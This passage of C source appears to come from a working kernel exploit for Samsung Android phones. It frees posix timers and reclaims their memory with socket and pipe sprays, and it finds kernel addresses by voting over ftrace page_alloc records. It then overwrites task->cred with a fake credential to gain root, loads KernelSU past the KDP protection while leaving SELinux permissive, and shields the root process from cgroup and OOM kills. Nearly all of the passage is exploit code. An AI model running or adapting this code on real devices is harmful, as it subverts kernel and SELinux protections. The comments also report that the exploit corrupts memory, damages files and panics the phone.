             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;
    unsigned long long expected_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            if (base == LINEAR_MAP_BASE)
                expected_cnt++;
            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    logf("[base-plant] best=%#llx count=%llu expected=%#llx count=%llu\n",
         best_base, best_cnt, LINEAR_MAP_BASE, expected_cnt);
    return expected_cnt >= 8 && best_cnt >= 8 &&
                   best_base == LINEAR_MAP_BASE
               ? LINEAR_MAP_BASE
               : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long ptrs[512];
    unsigned long long site0 = 0;
    int made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    logf("[base] made=%d raw=%ld bytes\n", made, n);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        unsigned ids[2] = {g_t_page_alloc, g_t_page_free};

        if (c != 512 || !site0 || !pointers_unique(ptrs, 512))
        {
            logf("[-] base calibration invalid timers=%d/512 site=%#llx "
                 "unique=%d\n", c, site0,
                 c == 512 ? pointers_unique(ptrs, 512) : 0);
            return 0;
        }
        {
            unsigned long long slide = site0 - STATIC_TIMER_SITE;

            if ((int64_t)slide < -0x2000000LL ||
                (int64_t)slide > 0x2000000LL ||
                (slide & 0xffffULL))
            {
                logf("[-] implausible timer-site slide=%#llx site=%#llx\n",
                     slide, site0);
                return 0;
            }
            g_slide = slide;
            g_slide_set = 1;
        }

        /*
         * Event IDs are boot-assigned and the initial alloc/free pairing is
         * unordered.  Try both candidates and accept only the one whose
         * order-1 PFNs reproduce the XBL/config-derived direct-map base.
         */
        for (int pass = 0; pass < 2; pass++)
        {
            unsigned long long recent[64];
            unsigned long long expected = 0;
            int rn = 0;

            for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
            {
                unsigned long long pfn = u64(raw, i);

                if (pfn >= (1ULL << 26) ||
                    (int)u32(raw, i + 8) != 1 ||
                    u32(raw, i - 4) != (unsigned)me ||
                    (u32(raw, i - 8) & 0xffff) != ids[pass])
                    continue;
                if (rn == 64)
                    memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
                recent[rn++] = pfn;
            }
            for (int i = 0; i < c; i++)
            {
                unsigned long long slab = ptrs[i] & ~0x1fffULL;

                for (int j = 0; j < rn; j++)
                    if (slab - (recent[j] << 12) == LINEAR_MAP_BASE)
                        expected++;
            }
            logf("[base] pass=%d id=%u timers=%d pfns=%d expected=%#llx "
                 "votes=%llu slide=%#llx\n", pass, ids[pass], c, rn,
                 LINEAR_MAP_BASE, expected, g_slide);
            if (expected >= 4)
            {
                g_t_page_alloc = ids[pass];
                g_t_page_free = ids[1 - pass];
                return LINEAR_MAP_BASE;
            }
        }
    }
    return 0;
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

/*
 * Drain the posix_timers_cache SLUB partial list.  If the victim slab stays
 * on the partial list instead of returning to the buddy allocator, our
 * order-1 reclaim can never land on it.  Freeing every held timer and then
 * churning a large batch (alloc+free) empties the partial slabs so the next
 * freed victim slab goes back to the buddy, where the spray picks it up.
 */
static void drain_timers(void)
{
    struct sigevent ev;
    static timer_t tmp[4096];

    if (g_prefill)
    {
        for (int i = 0; i < PREFILL_TIMERS; i++)
            timer_delete(g_prefill[i]);
        free(g_prefill);
        g_prefill = NULL;
    }
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 1024; i++)
        timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]);
    for (int i = 0; i < 1024; i++)
        timer_delete(tmp[i]);
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int target_gone(void)
{
    return getppid() != (pid_t)atomic_load(&g_target_tgid);
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
    {
        if (target_gone())
            _exit(0);
        sched_yield();
    }
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)))
    {
        if (target_gone())
            _exit(0);
        sched_yield();
    }
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        if (target_gone())
            _exit(0);
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 25000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void drain_spray(int fake);

/* Android init kills adbd's entire cgroup on USB configuration changes.
 * setsid() changes the POSIX session, not the cgroup.  A holder with stale
 * timer children must leave that service cgroup once it obtains uid 0. */
static int read_unified_cgroup(char *path, size_t capacity)
{
    FILE *f = fopen("/proc/self/cgroup", "r");
    char line[256];
    int found = 0;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        if (strncmp(line, "0::", 3))
            continue;
        size_t length = strcspn(line + 3, "\r\n");
        if (!length || length >= capacity)
            break;
        memcpy(path, line + 3, length);
        path[length] = '\0';
        found = 1;
        break;
    }
    fclose(f);
    if (!found)
        errno = EINVAL;
    return found ? 0 : -1;
}

/* The BZK6 KernelSU driver can be live while its direct grant ioctl refuses
 * the Shizuku shell UID.  The selected Manager may still authorize su -c for
 * that UID.  Move this exact parent PID from a short-lived root child so the
 * unreaped timer children remain attached to their living parent. */
static int move_holder_with_su(pid_t holder)
{
    char command[128];
    pid_t child;
    int status;

    if (snprintf(command, sizeof(command),
                 "printf %ld > /sys/fs/cgroup/system/uid_0/cgroup.procs",
                 (long)holder) >= (int)sizeof(command))
    {
        errno = EOVERFLOW;
        return -1;
    }
    child = fork();
    if (child < 0)
        return -1;
    if (child == 0)
    {
        execl("/system/bin/su", "su", "-c", command, (char *)NULL);
        _exit(127);
    }
    for (int i = 0; i < 50; i++)
    {
        pid_t done = waitpid(child, &status, WNOHANG);
        if (done == child)
        {
            if (WIFEXITED(status) && WEXITSTATUS(status) == 0)
                return 0;
            errno = EACCES;
            return -1;
        }
        if (done < 0)
            return -1;
        usleep(100000);
    }
    kill(child, SIGKILL);
    (void)waitpid(child, &status, 0);
    errno = ETIMEDOUT;
    return -1;
}

static int detach_held_zombies_from_adbd(void)
{
    static const char safe_group[] = "/system/uid_0";
    static const char safe_procs[] =
        "/sys/fs/cgroup/system/uid_0/cgroup.procs";
    static int detached_logged;
    static int failure_logged;
    char before[128] = "unknown", after[128], pid[32];
    int fd, length, saved_errno;

    if (!g_held)
        return 0;
    if (read_unified_cgroup(before, sizeof(before)))
        goto failed;
    if (strcmp(before, safe_group))
    {
        if (geteuid() != 0)
        {
            if (move_holder_with_su(getpid()))
                goto failed;
        }
        else
        {
            length = snprintf(pid, sizeof(pid), "%ld\n", (long)getpid());
            if (length <= 0 || length >= (int)sizeof(pid))
                goto failed;
            fd = open(safe_procs, O_WRONLY | O_CLOEXEC);
            if (fd < 0)
                goto failed;
            if (write_nointr(fd, pid, (size_t)length) != length)
            {
                saved_errno = errno;
                close(fd);
                errno = saved_errno;
                goto failed;
            }
            close(fd);
        }
    }
    if (read_unified_cgroup(after, sizeof(after)) ||
        strcmp(after, safe_group))
        goto failed;
    if (!detached_logged++)
        logf("HOLDER_CGROUP_DETACHED pid=%ld from=%s to=%s\n",
             (long)getpid(), before, after);
    return 0;

failed:
    saved_errno = errno;
    if (!failure_logged++)
        logf("HOLDER_CGROUP_UNSAFE pid=%ld uid=%ld euid=%ld "
             "source=%s errno=%d\n", (long)getpid(), (long)getuid(),
             (long)geteuid(), before, saved_errno);
    return -1;
}

static void park_forever(const char *why)
{
    if (g_held && geteuid() == 0)
        (void)detach_held_zombies_from_adbd();
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    /*
     * Stop the vm helpers before sleeping: the lockers spin mprotect loops
     * pinned to CPUs 1/3 and the killer spins tgkill on CPU 2, and a parked
     * parent never reaps them.  Left running they starve the softdog kthread
     * and the phone panics with "Software Watchdog Timer expired 100s"
     * a few minutes later.  g_stop ends the mprotect loop; exec_tid=1 makes
     * the killer's tgkill fail with ESRCH (no such tid in the target) so it
     * takes its exit path instead of spinning forever.
     */
    atomic_store(&g_exec_tid, 1);
    atomic_store(&g_stop, 1);
    /*
     * Release every spray page before sleeping.  A parked process holding
     * ~2GB of queued skb/pipe data starves kernel threads and the softdog
     * panics the phone ~100s later (verified twice in kmsg).  Freeing the
     * pages is safe here: caught payload pages are only needed until their
     * erase fires (run_plant drains those itself on every exit path), and
     * the one page that must survive -- the fake cred the root child runs
     * on -- is kept by the g_cred_live guard below.
     */
    if (!g_cred_live && !g_pipe_backing_active)
    {
        drain_spray(0);
        drain_spray(1);
    }
    /*
     * Survive the caller's teardown.  Shizuku kills the whole process
     * group when the UserService is unbound, and an interactive adb shell
     * sends SIGHUP on disconnect.  Either death reparents the held
     * zombies to init, which reaps them -- release_task() then runs
     * cleanup_timerqueue() on their stale nodes, which sit inside pages
     * the drain just freed and the allocator already handed out again.
     * That use-after-free write corrupts arbitrary live kernel data
     * (observed: system-wide app kills, damaged on-disk file metadata,
     * panic).  Detach from the adbd cgroup after obtaining uid 0, then
     * detach the POSIX session and ignore catchable termination signals.
     * Neither setsid nor the OOM score prevents init's cgroup SIGKILL.
     */
    signal(SIGTERM, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    (void)setsid();
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    /*
     * Single node at `off` only.  The frag page_offset is 0 (verified in
     * disasm), so the node lands exactly at V+0x78.  Do NOT tile at a 0x18
     * stride in mode 2: the extra parent/target pairs land inside the fake
     * cred (egid/fsuid +0x18, session_keyring +0x58, process_keyring +0x60,
     * request_key_auth +0x70) and the child oopses the moment it reads its
     * cred.  A memset-0 remainder is safe: rb_next() on a zeroed node
     * returns NULL, so the posix-cpu-timers exit loop still terminates.
     */
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/* Final stage: hand the root child off to KernelSU (ksud late-load).
 * Shape copied verbatim from BuSung-dev/Root-My-Galaxy-Payloads
 * su_daemon.c:run_kernelsu_late_load -- the upstream flow verified across
 * the supported Samsung fleet (fusion-s24u inherited it from them):
 *   - ksud late-load --package-name me.weishu.kernelsu
 *     (the older fake-cred route omitted --allow-shell;
 *      no --kmi: ksud picks its embedded module from the running kernel)
 *   - executed through the /system/bin/logcat bind mount the C side set up
 *     in a private mount namespace (Android 16+ KDP SIGKILLs a directly
 *     exec'ed kdp-variant ksud); the namespace dies with this worker, so
 *     the bind mount never outlives the stage
 *   - NO manual SELinux re-enforce: RootMyGalaxy's exploit leaves
 *     permissive on success (root.c "selinux left" path) and never
 *     restores it from userspace.  Our earlier manual re-enforce raced
 *     ksud's own restore and killed system_server on OneUI 8 ("failed to
 *     set system property" crash loop -> UI restart -> panic).
 *   - NO daemon start, NO --version probe (a direct ksud exec gets
 *     KDP-killed and only adds "Killed" noise), NO pm/find ladder. */
static void write_ksu_script(void)
{
    static const char script[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] begin uid=$(id -u) enf=$(getenforce)\"\n"
        "echo \"[ksu] ctx=$(cat /proc/self/attr/current 2>/dev/null)\"\n"
        "KSUD=/data/local/tmp/w/ksud\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
        "if [ ! -x \"$KSUD\" ]; then echo '[ksu] ksud missing'; exit 1; fi\n"
        "echo \"[ksu] ksud=$KSUD size=$(stat -c %s \"$KSUD\" 2>/dev/null)\"\n"
        /* late-load registers the module asynchronously; probe with a
         * settle delay like the reference does (sleep before grep). */
        "live() { sleep 1; grep -qi kernelsu /proc/modules 2>/dev/null "
        "&& echo yes || echo no; }\n"
        "LIVE=$(live)\n"
        "echo \"[ksu] live_initial=$LIVE\"\n"
        "if [ \"$LIVE\" = yes ]; then\n"
        "  echo '[ksu] already_live'\n"
        "  exit 0\n"
        "fi\n"
        /* If the C-side bind mount worked, /system/bin/logcat IS ksud
         * (KDP-safe path).  Real logcat never prints ksud/KernelSU.
         * No --ephemeral: the e1s pair's ksud does not have that option
         * (verified: late-load --help lists only magica/allow-shell/
         * post-magica/kmi/package-name); plain late-load performs the
         * full install, which is the device-tested flow for these pairs. */
        "if /system/bin/logcat --version 2>/dev/null | "
        "grep -qiE 'ksud|kernelsu'; then\n"
        "  echo '[ksu] bind mount active, exec via logcat path'\n"
        "  /system/bin/logcat late-load "
        "--package-name me.weishu.kernelsu\n"
        "  RC=$?\n"
        "else\n"
        "  echo '[ksu] no bind mount; direct exec (KDP may kill)'\n"
        "  \"$KSUD\" late-load "
        "--package-name me.weishu.kernelsu\n"
        "  RC=$?\n"
        "fi\n"
        "echo \"[ksu] late-load rc=$RC\"\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then "
        "echo '[ksu] module live'; else echo '[ksu] module NOT live'; fi\n"
        /* Evidence that must survive a panic: the module's klog (KDP/RKP
         * detection, hook installation) is only in dmesg. */
        "dmesg | tail -n 4000 > /data/local/tmp/w/dmesg_after_load.log "
        "2>&1\n"
        "echo \"[ksu] enf=$(getenforce)\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script, sizeof(script) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

/*
 * Authoritative KSU check, copied from RootMyGalaxy-Payloads
 * su_daemon.c:verify_kernelsu_control: the KSU driver hands its control
 * fd out through the reboot() backdoor, then KSU_GET_INFO reports the
 * live module state (fusion-s24u verified output on this device family:
 * "KernelSU control verified version=32601 flags=0x5 uapi=2").  On a
 * stock kernel the magic reboot is just an EINVAL no-op.
 */
static int verify_ksu_control(void)
{
    struct ksu_get_info_cmd
    {
        uint32_t version;
        uint32_t flags;
        uint32_t features;
        uint32_t uapi_version;
    };
    struct ksu_get_info_cmd info;
    /* The backdoor writes the fd as a 32-bit int at the given pointer
     * (verified on-device: a 64-bit holder keeps its upper -1 bytes and
     * reads as negative).  RootMyGalaxy uses int fd as well. */
    int fd = -1;
    int ret;

    syscall(SYS_reboot, 0xDEADBEEFUL, 0xCAFEBABEUL, 0, &fd);
    if (fd < 0)
    {
        logf("[-] KSU control verify: driver fd unavailable\n");
        return 1;
    }
    memset(&info, 0, sizeof(info));
    ret = ioctl(fd, _IOR('K', 2, struct ksu_get_info_cmd), &info);
    if (ret != 0 || info.version == 0 ||
        (info.flags & 1U) == 0 || (info.flags & 4U) == 0)
    {
        close(fd);
        logf("[-] KSU control verify failed ret=%d errno=%d version=%u "
             "flags=0x%x uapi=%u features=0x%x\n",
             ret, errno, info.version, info.flags, info.uapi_version,
             info.features);
        return 1;
    }
    logf("[+] KSU control verified version=%u flags=0x%x uapi=%u "
         "features=0x%x\n",
         info.version, info.flags, info.uapi_version, info.features);
    if (g_held)
    {
        static const char oom_protect[] = "-1000\n";
        static int grant_warning_logged;
        int oomfd;

        errno = 0;
        ret = ioctl(fd, _IO('K', 1), NULL);
        if (ret != 0 || geteuid() != 0)
        {
            /* The live driver can refuse a direct grant to Shizuku's shell
             * UID even though the selected Manager allows su -c. This does
             * not invalidate KSU_GET_INFO or the subsequent kernel cleanup. */
            if (!grant_warning_logged++)
                logf("[!] KSU holder direct grant unavailable ret=%d errno=%d "
                     "euid=%d; control remains valid\n", ret, errno, geteuid());
            close(fd);
            return 0;
        }
        oomfd = open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC);
        if (oomfd < 0 ||
            write_nointr(oomfd, oom_protect,
                         sizeof(oom_protect) - 1) !=
                (ssize_t)(sizeof(oom_protect) - 1))
        {
            logf("[-] KSU holder OOM protection failed errno=%d\n", errno);
            if (oomfd >= 0)
                close(oomfd);
            close(fd);
            return 1;
        }
        close(oomfd);
        (void)setpriority(PRIO_PROCESS, 0, -20);
        (void)prctl(PR_SET_NAME, "s25-root-holder", 0, 0, 0);
        logf("[+] held-zombie holder OOM-protected uid=%d euid=%d "
             "oom_score_adj=-1000\n", getuid(), geteuid());
    }
    close(fd);
    return 0;
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw,
                      unsigned long long static_target);

/* One-shot non-zero-pointer write to an absolute (already slid) address. */
static int run_plant_once(unsigned long long target, unsigned char *raw,
                          struct plant_res *out)
{
    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(out, 0, sizeof(*out));
        logf("[+] stage once target=%#llx attempt=%d\n", target, attempt);
        run_plant(target, 1, 4, out, raw, 0);
        if (out->ok)
            return 0;
        if (!out->retry)
            break;
    }
    logf("[-] once write failed target=%#llx\n", target);
    return -1;
}

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out, unsigned long long static_target){
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw, static_target);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 10
#define SPRAY_SOCKS 4096
#define SPRAY_PRE 4000
#define SPRAY_POST 20000
#define PIPE_SPRAY_N 128
#define PIPE_PAGES_PER 4
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_fpool[SPRAY_SOCKS][2]; /* alternate/long-lived backing pool */
static int g_fpool_n;
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];
static _Atomic int g_spray_ready[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int (*pool)[2];
    int pool_n;
    int sock_first, sock_count, cpu, idx;
};

static int ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return g_pool_n >= SPRAY_THREADS &&
                       g_fpool_n >= SPRAY_THREADS
                   ? 0
                   : -1;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        if (fcntl(g_pool[i][0], F_SETFL, O_NONBLOCK) != 0)
            return -1;
        g_pool_n++;
    }
    /*
     * Separate pool for the mode-2 fake-cred plant: its reclaimed page holds
     * the fake cred that task->cred points at, so it must never be drained
     * once the plant succeeds.  Every later zero-mode plant drains only
     * g_pool.
     */
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_fpool[i]))
            break;
        setsockopt(g_fpool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_fpool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        if (fcntl(g_fpool[i][0], F_SETFL, O_NONBLOCK) != 0)
            return -1;
        g_fpool_n++;
    }
    logf("[+] spray pools primary=%d alternate=%d\n",
         g_pool_n, g_fpool_n);
    return g_pool_n >= SPRAY_THREADS &&
                   g_fpool_n >= SPRAY_THREADS
               ? 0
               : -1;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
